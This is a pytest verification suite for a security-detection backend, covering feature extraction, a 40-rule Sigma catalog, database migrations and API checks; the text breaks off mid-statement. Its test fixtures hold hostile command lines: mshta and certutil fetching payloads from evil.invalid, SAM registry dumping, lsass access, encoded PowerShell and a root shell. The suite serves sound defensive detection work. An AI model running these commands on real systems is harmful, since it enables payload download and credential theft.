"""
AutoSOC Day 42 Verification Suite — Week 6 Formal Backend Closeout

Verifies the complete Week 6 security data layer backend pipeline without
implementing Week 7 alerting, deduplication workflows, or behavioral features:
  1. Six-namespace deterministic feature extraction (`categorical`, `network`,
     `process`, `file`, `dns`, `temporal`) across supported sources, boundary
     cases, malformed/unsupported inputs, sync/async parity, and JSONB readiness.
  2. Integrated 40-rule Sigma engine & catalog verification (unique UUIDs,
     deterministic hashes, strict validation, size/count bounds, positive/negative/
     missing-field evaluation, unsupported logsource/field rejection, API parity).
  3. PostgreSQL Migrations 001-009 and ORM metadata parity (columns, types,
     nullability, unique/check/FK RESTRICT constraints, indexes, idempotency,
     and live constraint enforcement without disturbing existing rows).
  4. Concurrency hardening, FK RESTRICT integrity, secret redaction under failure,
     and read-only Week 7 detection-result interface boundary verification.
  5. Controlled end-to-end HTTP + KafkaIngestionBridge pipeline verification
     (raw -> normalized -> features -> Sigma -> detection_results -> API) under
     process-scoped opt-in with automatic restore to SIGMA_DETECTION_ENABLED=False.
"""

import asyncio
import copy
from datetime import datetime, timedelta, timezone
import json
from pathlib import Path
import sys
import threading
from typing import Any, Dict, List, Optional, Tuple
from uuid import UUID, uuid4

import httpx
import pytest
from sqlalchemy import delete, func, select, text
from sqlalchemy.exc import IntegrityError
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import NullPool

BACKEND_ROOT = Path(__file__).resolve().parents[1]
REPO_ROOT = BACKEND_ROOT.parent
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from main import create_app  # noqa: E402
from app.api.v1.endpoints.events import get_ingestion_service  # noqa: E402
from app.core.config import Settings, settings  # noqa: E402
from app.core.logging import sanitize_log_text  # noqa: E402
from app.db.base import Base  # noqa: E402
from app.db.session import (  # noqa: E402
    _init_db_schema,
    close_db,
    engine as global_db_engine,
    get_db,
)
from app.detection.models import (  # noqa: E402
    DetectionLifecycleHistoryRecord,
    DetectionRecord,
    DetectionResultRecord,
)
from app.detection.result_service import (  # noqa: E402
    DetectionResultPipelineService,
    to_detection_result_dto,
)
from app.detection.results_repository import (  # noqa: E402
    DetectionResultPersistenceError,
    persist_detection_result,
    query_detection_results,
)
from app.detection.sigma_catalog import SigmaCatalogService  # noqa: E402
from app.detection.sigma_config import (  # noqa: E402
    DEFAULT_RULES_DIR,
    DEFAULT_SIGMA_MAX_RULES,
    DEFAULT_SIGMA_MAX_RULE_BYTES,
    MAX_SIGMA_MAX_RULES,
    SigmaConfig,
    SigmaConfigurationError,
)
from app.detection.sigma_engine import SigmaDetectionEngine  # noqa: E402
from app.detection.sigma_factory import (  # noqa: E402
    create_sigma_engine_bundle,
    resolve_app_runtime_detection_hook,
    resolve_safe_runtime_detection_hook,
)
from app.detection.sigma_pipeline import (  # noqa: E402
    AUTOSOC_SIGMA_FIELD_MAP,
    MAX_SIGMA_YAML_BYTES,
    SigmaUnsupportedRuleError,
    load_sigma_rules_from_directory,
    parse_sigma_rule_yaml,
)
from app.events.features import (  # noqa: E402
    DeterministicFeatureExtractor,
    FeatureExtractionConfig,
    FeatureExtractionError,
)
from app.events.ingestion_service import IngestionService  # noqa: E402
from app.events.kafka_bridge import KafkaIngestionBridge  # noqa: E402
from app.events.kafka_contract import KafkaTopic  # noqa: E402
from app.events.models import EventEnrichment, NormalizedEvent, RawEventEnvelope  # noqa: E402
from app.events.normalization_service import NormalizationService  # noqa: E402
from app.events.normalizer import DeterministicEventNormalizer  # noqa: E402
from app.events.schemas import (  # noqa: E402
    CategoricalFeatures,
    DnsFeatures,
    EventFeatures,
    FileFeatures,
    NetworkFeatures,
    ProcessFeatures,
    TemporalFeatures,
)
from app.events.validation import compute_raw_hash  # noqa: E402
from app.services.kafka_client import KafkaService  # noqa: E402
from app.services.redis_client import RedisService, build_raw_hash_dedup_key  # noqa: E402
from tests.test_day34_redis_kafka_runtime import (  # noqa: E402
    FakeKafkaConsumer,
    FakeKafkaMessage,
    RecordingKafkaProducer,
)
from tests.test_day39_sigma_exec_lolbin_rules import (  # noqa: E402
    _T1059_CASES,
    _T1218_CASES,
)
from tests.test_day40_sigma_batch2_rules import (  # noqa: E402
    _DAY40_CALIBRATION_CASES,
)
from tests.test_day41_sigma_network_dns_cross_fp import (  # noqa: E402
    _auth_syslog,
    _build_batch3_calibration_matrix,
    _normalize as _normalize_sample,
    _suricata_json,
    _sysmon_process_create_xml,
    _sysmon_xml,
    _winsec_xml,
    _zeek_json,
)

_LIVE_SENSOR_PREFIX = "day42-dj-live-"
_MIGRATIONS_DIR = REPO_ROOT / "backend" / "app" / "db" / "migrations"


def _recent_utc_iso(offset_seconds: int = 0) -> str:
    dt = datetime.now(timezone.utc) - timedelta(minutes=2) + timedelta(seconds=offset_seconds)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _make_mshta_dual_envelope(
    sensor_tag: str,
    *,
    pid: int = 4201,
    ingestion_id: Optional[str] = None,
    extra_cmd: str = "",
) -> Dict[str, Any]:
    ev_ts = _recent_utc_iso(0)
    in_ts = _recent_utc_iso(1)
    cmd = f"mshta.exe http://evil.invalid/day42_{pid}.hta {extra_cmd}".strip()
    raw_xml = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
        f"<EventRecordID>{pid}</EventRecordID><TimeCreated SystemTime='{ev_ts}'/>"
        f"<Computer>wkst-day42-{pid}.corp.local</Computer></System><EventData>"
        "<Data Name='User'>CORP\\alice</Data>"
        "<Data Name='Image'>C:\\Windows\\System32\\mshta.exe</Data>"
        f"<Data Name='CommandLine'>{cmd}</Data>"
        "<Data Name='ParentImage'>C:\\Program Files\\Microsoft Office\\Office16\\WINWORD.EXE</Data>"
        f"<Data Name='ProcessId'>{pid}</Data>"
        "<Data Name='ParentProcessId'>1040</Data>"
        "</EventData></Event>"
    )
    return {
        "ingestion_id": ingestion_id or str(uuid4()),
        "source_type": "sysmon",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(raw_xml),
        "raw_payload": raw_xml,
    }


def _make_zeek_dns_c2_envelope(sensor_tag: str, seq: int = 1) -> Dict[str, Any]:
    ev_ts = datetime.now(timezone.utc) - timedelta(minutes=2)
    in_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "ts": round(ev_ts.timestamp(), 3),
            "uid": f"ZDNS42_{seq}",
            "log_type": "dns",
            "id.orig_h": f"10.0.42.{(seq % 200) + 1}",
            "id.resp_h": "198.51.100.53",
            "id.resp_p": 53,
            "proto": "udp",
            "query": f"k9q8w7e6r5t4y3u2i1o0p9a8s7d6f5g4.{seq}.tunnel.invalid",
            "qtype_name": "NULL",
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "zeek",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


def _make_benign_suricata_envelope(sensor_tag: str, seq: int = 1) -> Dict[str, Any]:
    ev_ts = _recent_utc_iso(0)
    in_ts = _recent_utc_iso(1)
    payload = json.dumps(
        {
            "timestamp": ev_ts,
            "event_type": "alert",
            "host": f"sur-day42-{seq}.corp.local",
            "src_ip": f"10.0.42.{(seq % 200) + 1}",
            "dest_ip": "93.184.216.34",
            "alert": {"severity": 1, "action": "allowed", "signature": f"ET INFO Query {seq}", "category": "Misc activity"},
        }
    )
    return {
        "ingestion_id": str(uuid4()),
        "source_type": "suricata",
        "sensor_id": sensor_tag,
        "ingest_time": in_ts,
        "raw_hash": compute_raw_hash(payload),
        "raw_payload": payload,
    }


async def _ensure_pg_ready_or_skip() -> str:
    pg_uri = settings.async_database_uri
    if not pg_uri.startswith("postgresql+asyncpg://"):
        pytest.skip(f"PostgreSQL backend not active: {pg_uri}")
    try:
        global_db_engine.sync_engine.dispose(close=False)
        try:
            await asyncio.wait_for(_init_db_schema(), timeout=15.0)
        finally:
            await close_db()
            await global_db_engine.dispose()
    except Exception as exc:
        pytest.skip(f"Live PostgreSQL unavailable for Day 42 verification: {exc}")
    return pg_uri


async def _cleanup_day42_pg(pg_fac: async_sessionmaker[AsyncSession]) -> None:
    async with pg_fac() as s:
        subq_norm = select(NormalizedEvent.event_id).where(
            NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        subq_raw = select(RawEventEnvelope.ingestion_id).where(
            RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
        )
        await s.execute(
            delete(DetectionResultRecord).where(
                DetectionResultRecord.source_event_id.in_(subq_norm)
            )
        )
        await s.execute(
            delete(EventEnrichment).where(EventEnrichment.ingestion_id.in_(subq_raw))
        )
        await s.execute(
            delete(NormalizedEvent).where(
                NormalizedEvent.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.execute(
            delete(RawEventEnvelope).where(
                RawEventEnvelope.sensor_id.like(f"{_LIVE_SENSOR_PREFIX}%")
            )
        )
        await s.commit()


def _make_pg_app(pg_fac: async_sessionmaker[AsyncSession]) -> Any:
    app = create_app()

    async def _override_db():
        async with pg_fac() as s:
            yield s

    app.dependency_overrides[get_db] = _override_db
    return app


# ---------------------------------------------------------------------------
# 1. Six-Namespace Deterministic Feature Extraction Verification
# ---------------------------------------------------------------------------


def test_day42_feature_extraction_six_namespaces_contracts_and_boundaries() -> None:
    """
    Verify all 6 canonical EventFeatures namespaces across supported sources,
    deterministic output, boundaries, malformed/unsupported rejection,
    non-fabrication guarantees, ORM/JSONB compatibility, and sync/async parity.
    """
    extractor = DeterministicFeatureExtractor()
    normalizer = DeterministicEventNormalizer()

    expected_ns = {
        "categorical": set(CategoricalFeatures.model_fields.keys()),
        "network": set(NetworkFeatures.model_fields.keys()),
        "process": set(ProcessFeatures.model_fields.keys()),
        "file": set(FileFeatures.model_fields.keys()),
        "dns": set(DnsFeatures.model_fields.keys()),
        "temporal": set(TemporalFeatures.model_fields.keys()),
    }
    assert set(EventFeatures.model_fields.keys()) == set(expected_ns.keys())
    assert "behavioral" not in EventFeatures.model_fields
    assert "time_since_last_event_from_host" not in TemporalFeatures.model_fields

    # Normalize representative events from all 5 supported parser sources
    raw_samples = [
        (
            "sysmon",
            _sysmon_process_create_xml(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=",
                parent_image=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
            ),
        ),
        (
            "zeek",
            _zeek_json(
                "dns",
                {
                    "uid": "DAY42-DNS",
                    "id.orig_h": "198.51.100.44",
                    "id.resp_h": "10.0.4.10",
                    "id.resp_p": 4444,
                    "proto": "udp",
                    "query": "a1b2c3d4.sub1.evil.example.",
                    "qtype_name": "TXT",
                },
            ),
        ),
        (
            "suricata",
            _suricata_json(
                {
                    "event_type": "alert",
                    "src_ip": "198.51.100.77",
                    "dest_ip": "10.0.2.20",
                    "dest_port": 443,
                    "proto": "TCP",
                    "alert": {"severity": 2, "signature": "Test Suricata Alert", "category": "Attempted Admin"},
                    "fileinfo": {"filename": "/tmp/dropper.ps1"},
                }
            ),
        ),
        (
            "windows_event_log",
            _winsec_xml(4625, {"TargetUserName": "alice", "IpAddress": "203.0.113.90", "LogonType": "3"}),
        ),
        (
            "auth",
            _auth_syslog("Failed password for root from 203.0.113.10 port 2222 ssh2"),
        ),
    ]

    for src_type, payload in raw_samples:
        norm_res = normalizer.normalize_envelope(
            {
                "ingestion_id": str(uuid4()),
                "source_type": src_type,
                "sensor_id": f"{_LIVE_SENSOR_PREFIX}feat-{src_type}",
                "ingest_time": _recent_utc_iso(),
                "raw_hash": compute_raw_hash(payload),
                "raw_payload": payload,
            }
        )
        assert norm_res.event is not None
        snap_before = copy.deepcopy(norm_res.model_dump())

        # Extract from NormalizationResult, NormalizedSecurityEvent dict, and ORM NormalizedEvent
        feats_from_res = extractor.extract_features(norm_res)
        feats_from_ev = extractor.extract_features(norm_res.event.model_dump())
        orm_row = NormalizedEvent(
            id=10,
            event_id=norm_res.event.event_id,
            raw_envelope_id=10,
            ingestion_id=norm_res.event.ingestion_id,
            event_timestamp=norm_res.event.timestamp,
            source_type=src_type,
            sensor_id=f"{_LIVE_SENSOR_PREFIX}feat-{src_type}",
            event_category=norm_res.event.event_category.value,
            event_type=norm_res.event.event_type,
            host=norm_res.event.host,
            user_name=norm_res.event.user,
            source_ip=norm_res.event.source_ip,
            destination_ip=norm_res.event.destination_ip,
            source_port=norm_res.event.source_port,
            destination_port=norm_res.event.destination_port,
            protocol=norm_res.event.protocol.value if norm_res.event.protocol else None,
            process=norm_res.event.process,
            file_hash=norm_res.event.file_hash,
            domain=norm_res.event.domain,
            command_line=norm_res.event.command_line,
            severity=norm_res.event.severity,
            event_metadata=copy.deepcopy(norm_res.event.metadata),
            normalization_status=norm_res.normalization_status.value,
        )
        feats_from_orm = extractor.extract_features(orm_row)
        assert feats_from_res == feats_from_ev == feats_from_orm
        assert norm_res.model_dump() == snap_before  # non-mutating
        assert json.loads(json.dumps(feats_from_res)) == feats_from_res

        validated = EventFeatures(**feats_from_res)
        for ns_name, field_set in expected_ns.items():
            assert set(feats_from_res[ns_name].keys()) == field_set
        assert validated.categorical.source == src_type

    # Boundary & missing/null/malformed checks
    base_norm = {
        "event_id": str(uuid4()),
        "ingestion_id": str(uuid4()),
        "timestamp": "2026-12-07T08:59:59.000Z",  # Monday 08:59:59 UTC -> non-business hour
        "source": "zeek",
        "event_category": "network",
        "event_type": "network.dns",
        "host": "wks-boundary-01",
        "severity": 1,
        "source_ip": "not-an-ip",
        "destination_ip": "10.1.2.3",
        "destination_port": 1023,
        "process": "-",
        "file_hash": "unknown",
        "domain": "LOCALHOST.",
        "command_line": "hello\x00bad",
        "metadata": {
            "source_fields": {"conn_state": "SF", "orig_bytes": 999, "TargetFilename": "/x/.hidden"},
            "unmapped_custom_key": "must_not_create_feature",
        },
    }
    b_early = extractor.extract_event_features(base_norm)
    assert b_early.categorical.severity == 1
    assert b_early.categorical.is_internal_src is None
    assert b_early.categorical.is_internal_dst is True
    assert b_early.network.dst_port_well_known is True
    assert b_early.network.dst_port_suspicious is False
    assert b_early.network.is_external_to_internal is None
    assert b_early.process.process_name is None
    assert b_early.process.command_line_length is None  # control char safely nulled
    assert b_early.file.has_hash is None
    assert b_early.file.file_extension is None  # dotfile has no extension
    assert b_early.dns.domain_length == len("localhost")
    assert b_early.dns.tld is None
    assert b_early.temporal.day_of_week == 0
    assert b_early.temporal.hour_of_day == 8
    assert b_early.temporal.is_business_hours is False

    # Boundary shifts: 09:00 UTC business hour + suspicious port 4444 + ext .ps1 + file context
    in_hours = dict(
        base_norm,
        timestamp="2026-12-07T09:00:00.000Z",
        event_category="file",
        event_type="file.create",
        source="sysmon",
        source_ip="203.0.113.5",
        destination_port=4444,
        severity=5,
        process=r"C:\Temp\certutil.exe",
        command_line="certutil.exe -decode a.txt b.exe",
        domain="sub.a.example.org.",
        metadata={"parent_process": "WINWORD.EXE", "source_fields": {"TargetFilename": r"C:\Temp\a.PS1"}},
    )
    b_in = extractor.extract_event_features(in_hours)
    assert b_in.temporal.is_business_hours is True
    assert b_in.network.is_external_to_internal is True
    assert b_in.network.dst_port_well_known is False
    assert b_in.network.dst_port_suspicious is True
    assert b_in.process.is_lolbin is True
    assert b_in.process.parent_child_suspicious is True
    assert b_in.process.has_encoded_command is False
    b_enc = extractor.extract_event_features(
        dict(in_hours, command_line="powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA=")
    )
    assert b_enc.process.has_encoded_command is True
    assert b_in.file.has_hash is False  # file context without hash
    assert b_in.file.file_extension == ".ps1"
    assert b_in.dns.tld == "org"
    assert b_in.dns.subdomain_count == 2
    assert isinstance(b_in.dns.domain_entropy, float) and b_in.dns.domain_entropy > 0

    # End of business hours (17:00 UTC) and port bounds (0, 65535 vs invalid 65536/bool)
    b_close = extractor.extract_event_features(
        dict(base_norm, timestamp="2026-12-07T17:00:00.000Z", destination_port=65536)
    )
    assert b_close.temporal.is_business_hours is False
    assert b_close.network.dst_port_well_known is None
    assert b_close.network.dst_port_suspicious is None

    # Unsupported sources / ineligible statuses / invalid severities raise cleanly
    for bad_ev in (
        dict(base_norm, source="auditd"),
        dict(base_norm, disposition="rejected"),
        dict(base_norm, normalization_status="failed"),
        dict(base_norm, severity=0),
        dict(base_norm, severity=True),
        dict(base_norm, timestamp="2026-12-07T09:00:00"),  # naive timestamp
    ):
        with pytest.raises(FeatureExtractionError):
            extractor.extract_features(bad_ev)

    # Verify Sigma engine sync/async parity consumes exact extracted features
    report = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    engine = SigmaDetectionEngine(report.rules, feature_extractor=extractor)
    pos_norm = _normalize_sample(
        "sysmon",
        _sysmon_process_create_xml(
            r"C:\Windows\System32\mshta.exe",
            "mshta.exe http://evil.invalid/day42.hta",
            parent_image=r"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE",
        ),
    )
    sync_out = engine.evaluate_event_outcome(pos_norm)
    async_out = asyncio.run(engine.evaluate_event_outcome_async(pos_norm))
    batch_sync = engine.evaluate_batch([pos_norm])
    batch_async = asyncio.run(engine.evaluate_batch_async([pos_norm]))
    assert [r.detector_id for r in sync_out.results] == [r.detector_id for r in async_out.results]
    assert [r.detector_id for r in batch_sync.results] == [r.detector_id for r in batch_async.results]
    assert sync_out.results and sync_out.results[0].feature_snapshot == async_out.results[0].feature_snapshot


# ---------------------------------------------------------------------------
# 2. Integrated 40-Rule Sigma Catalog, Limits, Evaluation & API Parity
# ---------------------------------------------------------------------------


def test_day42_sigma_40_rule_catalog_limits_mappings_and_api_parity(
    tmp_path: Path,
) -> None:
    """
    Verify 40 loaded Sigma rules, unique UUIDs, strict zero-issue load,
    deterministic rule hashes, size/count limit enforcement, unsupported field
    non-fabrication, full 40-rule evaluation coverage, and catalog API parity.
    """
    report_a = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    report_b = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    assert report_a.loaded_count == 40
    assert report_a.issue_count == 0
    assert report_b.loaded_count == 40 and report_b.issue_count == 0

    ids_a = [r.metadata.rule_id for r in report_a.rules]
    assert len(ids_a) == 40
    assert len(set(ids_a)) == 40
    for rid in ids_a:
        assert UUID(rid).version in (4, None) or str(UUID(rid)) == rid.lower()

    hashes_a = {r.metadata.rule_id: r.metadata.rule_hash for r in report_a.rules}
    hashes_b = {r.metadata.rule_id: r.metadata.rule_hash for r in report_b.rules}
    assert hashes_a == hashes_b
    assert all(
        isinstance(h, str) and h.startswith("sha256:") and len(h) == 71
        for h in hashes_a.values()
    )

    # Disabled strict config remains inert; enabled strict config loads all 40 valid rules
    strict_disabled_cfg = SigmaConfig(enabled=False, fail_on_invalid_rules=True)
    strict_disabled_bundle = create_sigma_engine_bundle(config=strict_disabled_cfg)
    assert strict_disabled_bundle.enabled is False
    assert strict_disabled_bundle.engine is None
    assert strict_disabled_bundle.pipeline_service is None
    assert strict_disabled_bundle.loaded_rule_count == 0

    strict_enabled_cfg = SigmaConfig(enabled=True, fail_on_invalid_rules=True)
    strict_enabled_bundle = create_sigma_engine_bundle(config=strict_enabled_cfg)
    assert strict_enabled_bundle.enabled is True
    assert strict_enabled_bundle.loaded_rule_count == 40
    assert strict_enabled_bundle.issue_count == 0

    # Enforce rule-count & rule-byte bounds plus duplicate rule_id rejection
    with pytest.raises(SigmaConfigurationError):
        SigmaConfig(enabled=False, max_rules=0)
    with pytest.raises(SigmaConfigurationError):
        SigmaConfig(enabled=False, max_rules=MAX_SIGMA_MAX_RULES + 1)

    bounded_report = load_sigma_rules_from_directory(
        DEFAULT_RULES_DIR, max_rules=DEFAULT_SIGMA_MAX_RULES - 60  # max_rules=4 < 40
    )
    assert bounded_report.loaded_count == 4
    assert any(i.error_type == "rule_limit_exceeded" for i in bounded_report.issues)

    # Duplicate rule ID + oversized file rejection in an isolated tmp directory
    sample_rule_text = (DEFAULT_RULES_DIR / "win_powershell_encoded_command.yml").read_text(encoding="utf-8")
    (tmp_path / "r1.yml").write_text(sample_rule_text, encoding="utf-8")
    (tmp_path / "r2_dup.yml").write_text(sample_rule_text, encoding="utf-8")
    (tmp_path / "r3_huge.yml").write_text(
        sample_rule_text + "\n# " + ("x" * (DEFAULT_SIGMA_MAX_RULE_BYTES + 100)),
        encoding="utf-8",
    )
    tmp_report = load_sigma_rules_from_directory(
        tmp_path, trusted_root=tmp_path, max_rule_bytes=MAX_SIGMA_YAML_BYTES
    )
    assert tmp_report.loaded_count == 1
    assert any("Duplicate Sigma rule_id" in i.message for i in tmp_report.issues)
    assert any("exceeds maximum" in i.message.lower() or "size" in i.message.lower() for i in tmp_report.issues)

    # Verify unsupported Zeek/Linux/Sysmon logsources & unmapped fields fail or stay unmapped
    for bad_yaml in (
        "title: Bad Zeek Notice\nlogsource:\n  product: zeek\n  service: notice\ndetection:\n  sel:\n    note: Scan\n  condition: sel\n",
        "title: Bad Linux Su\nlogsource:\n  product: linux\n  service: su\ndetection:\n  sel:\n    user: root\n  condition: sel\n",
        "title: Bad Sysmon Corr\nlogsource:\n  product: windows\n  service: sysmon\ndetection:\n  sel:\n    EventID: 1\n  condition: sel | count() by host > 3\n",
    ):
        with pytest.raises(SigmaUnsupportedRuleError):
            parse_sigma_rule_yaml(bad_yaml)
    for forbidden_field in ("conn_state", "orig_bytes", "duration", "StartAddress", "note"):
        assert forbidden_field not in AUTOSOC_SIGMA_FIELD_MAP

    # Verify all 40 rules execute and match their respective normalized telemetry families
    engine, engine_report = SigmaDetectionEngine.from_directory()
    assert engine_report.loaded_count == 40
    probes: List[Tuple[str, Dict[str, Any]]] = [
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1001", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand SQBFAFgAKABOAGUAdwA="))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1002", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\certutil.exe", "certutil.exe -urlcache -split -f http://evil.invalid/a.exe"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1003", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", parent_image=r"C:\Program Files\Microsoft Office\WINWORD.EXE"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1004", _normalize_sample("zeek", _zeek_json("dns", {"uid": "D42-1004", "query": "a9f8c7b6d5e4f3a291827364.sub1.tunnel.example", "qtype_name": "A"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d1005", _normalize_sample("sysmon", _sysmon_process_create_xml(r"C:\Windows\System32\reg.exe", r"reg.exe save hklm\sam C:\Temp\sam.hiv"))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2001", _normalize_sample("sysmon", _sysmon_xml(10, {"SourceImage": r"C:\Tools\procdump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2002", _normalize_sample("sysmon", _sysmon_xml(13, {"EventType": "SetValue", "TargetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Persist", "Details": "powershell.exe -WindowStyle Hidden"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2003", _normalize_sample("zeek", _zeek_json("http", {"uid": "D42-2003", "method": "GET", "host": "evil.invalid", "uri": "/payload.ps1", "user_agent": "Mozilla/5.0"}))),
        ("6d4a8e21-8f2c-4a6b-9d1e-0a1b2c3d2004", _normalize_sample("auth", _auth_syslog("alice : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i", prog="sudo"))),
        *(
            (rid, _normalize_sample("sysmon", _sysmon_process_create_xml(pos[0][0], pos[0][1])))
            for rid, _, pos, _ in (*_T1059_CASES, *_T1218_CASES)
        ),
        *(
            (rid, _normalize_sample("sysmon", _sysmon_xml(pos[0][0], pos[0][1])))
            for rid, _, pos, _ in _DAY40_CALIBRATION_CASES
        ),
        *(
            (rid, _normalize_sample(pos[0][0], pos[0][1]))
            for rid, pos, _ in _build_batch3_calibration_matrix()
        ),
    ]
    matched: set[str] = set()
    for target_rid, ev in probes:
        out = engine.evaluate_event_outcome(ev)
        assert out.rules_executed == 40
        assert out.rule_errors == []
        hits = {r.detector_id for r in out.results}
        assert target_rid in hits
        matched.update(hits)
    assert matched == set(ids_a)

    # Missing-field + benign isolation
    benign_out = engine.evaluate_event_outcome(
        _normalize_sample(
            "suricata",
            _suricata_json({"event_type": "alert", "src_ip": "10.0.1.5", "dest_ip": "93.184.216.34", "alert": {"severity": 1, "action": "allowed", "signature": "ET INFO Benign"}}),
        )
    )
    assert benign_out.results == []

    # Verify HTTP catalog API & status contract parity against 40 rules
    from fastapi.testclient import TestClient

    client = TestClient(create_app())
    st_resp = client.get("/api/v1/detections/rules/sigma/status")
    assert st_resp.status_code == 200
    st_body = st_resp.json()
    assert st_body["runtime_enabled"] is False
    assert st_body["status"] == "disabled"
    assert st_body["catalog_available"] is True
    assert st_body["loaded_rules_count"] == 40
    assert st_body["invalid_rules_count"] == 0

    cat_resp = client.get("/api/v1/detections/rules/sigma?limit=50")
    assert cat_resp.status_code == 200
    cat_body = cat_resp.json()
    assert cat_body["total"] == 40
    assert cat_body["count"] == 40
    assert cat_body["has_more"] is False
    assert {item["rule_id"] for item in cat_body["items"]} == set(ids_a)
    for item in cat_body["items"]:
        assert item["rule_hash"] == hashes_a[item["rule_id"]]


# ---------------------------------------------------------------------------
# 3. PostgreSQL Migrations 001-009 & ORM Schema Parity Verification
# ---------------------------------------------------------------------------


def test_day42_pg_migrations_001_to_009_and_orm_schema_parity() -> None:
    """
    Verify SQL migrations 001-009 parity against live PostgreSQL tables, column
    types, nullability, indexes, unique/check/ON DELETE RESTRICT constraints,
    non-destructive idempotent `_init_db_schema()`, and live constraint rejection.
    """
    pg_uri = asyncio.run(_ensure_pg_ready_or_skip())

    expected_migrations = [
        "001_create_raw_event_envelopes.sql",
        "002_create_normalized_events.sql",
        "003_add_normalized_events_query_indexes.sql",
        "004_create_event_enrichments.sql",
        "005_create_detections.sql",
        "006_add_detection_lifecycle.sql",
        "007_harden_detection_lifecycle_constraints.sql",
        "008_harden_normalized_events_indexes_constraints.sql",
        "009_create_detection_results.sql",
    ]
    assert sorted(p.name for p in _MIGRATIONS_DIR.glob("*.sql")) == expected_migrations

    async def _run() -> None:
        pg_engine = create_async_engine(pg_uri, poolclass=NullPool)
        pg_fac = async_sessionmaker(
            pg_engine, class_=AsyncSession, expire_on_commit=False, autoflush=False
        )
        await _cleanup_day42_pg(pg_fac)

        try:
            # 1. Seed a sentinel row set before repeating _init_db_schema()
            norm_svc = NormalizationService()
            ing_svc = IngestionService(dedup_cache=None)
            sentinel_env = _make_mshta_dual_envelope(f"{_LIVE_SENSOR_PREFIX}sentinel", pid=4210)
            async with pg_fac() as s:
                ing_resp = await ing_svc.ingest_envelope(
                    s, sentinel_env, normalization_service=norm_svc, detection_hook=None
                )
                assert ing_resp.event_id is not None
                sentinel_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == ing_resp.event_id)
                )
                assert sentinel_norm is not None

            bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
            assert bundle.pipeline_service is not None
            async with pg_fac() as s:
                pipe_out = await bundle.pipeline_service.process_normalized_event(s, sentinel_norm)
                assert pipe_out["created"] == 2
                sentinel_det_ids = sorted(d.detection_id for d in pipe_out["results"])

            # Repeat schema init twice to prove non-destructive idempotency
            global_db_engine.sync_engine.dispose(close=False)
            try:
                await _init_db_schema()
                await _init_db_schema()
            finally:
                await close_db()
                await global_db_engine.dispose()

            async with pg_fac() as s:
                kept_raw = await s.scalar(
                    select(RawEventEnvelope).where(
                        RawEventEnvelope.ingestion_id == sentinel_env["ingestion_id"]
                    )
                )
                kept_norm = await s.scalar(
                    select(NormalizedEvent).where(NormalizedEvent.event_id == ing_resp.event_id)
                )
                kept_dets = (
                    await s.scalars(
                        select(DetectionResultRecord)
                        .where(DetectionResultRecord.source_event_id == ing_resp.event_id)
                        .order_by(DetectionResultRecord.detection_id.asc())
                    )
                ).all()
                assert kept_raw is not None and kept_raw.raw_hash == sentinel_env["raw_hash"]
                assert kept_norm is not None and kept_norm.host == sentinel_norm.host
                assert [d.detection_id for d in kept_dets] == sentinel_det_ids

                # 2. Verify all 6 migration tables match SQLAlchemy ORM metadata
                expected_tables = {
                    RawEventEnvelope.__tablename__,
                    NormalizedEvent.__tablename__,
                    EventEnrichment.__tablename__,
                    DetectionRecord.__tablename__,
                    DetectionLifecycleHistoryRecord.__tablename__,
                    DetectionResultRecord.__tablename__,
                }
                assert set(Base.metadata.tables.keys()) == expected_tables

                live_tables = set(
                    (
                        await s.scalars(
                            text("SELECT tablename FROM pg_tables WHERE schemaname = 'public'")
                        )
                    ).all()
                )
                assert expected_tables.issubset(live_tables)

                # Inspect columns, types & nullability across all 6 tables
                for tbl_name, orm_tbl in Base.metadata.tables.items():
                    col_rows = (
                        await s.execute(
                            text(
                                "SELECT column_name, data_type, character_maximum_length, is_nullable "
                                "FROM information_schema.columns "
                                "WHERE table_schema = 'public' AND table_name = :t"
                            ),
                            {"t": tbl_name},
                        )
                    ).all()
                    pg_cols = {
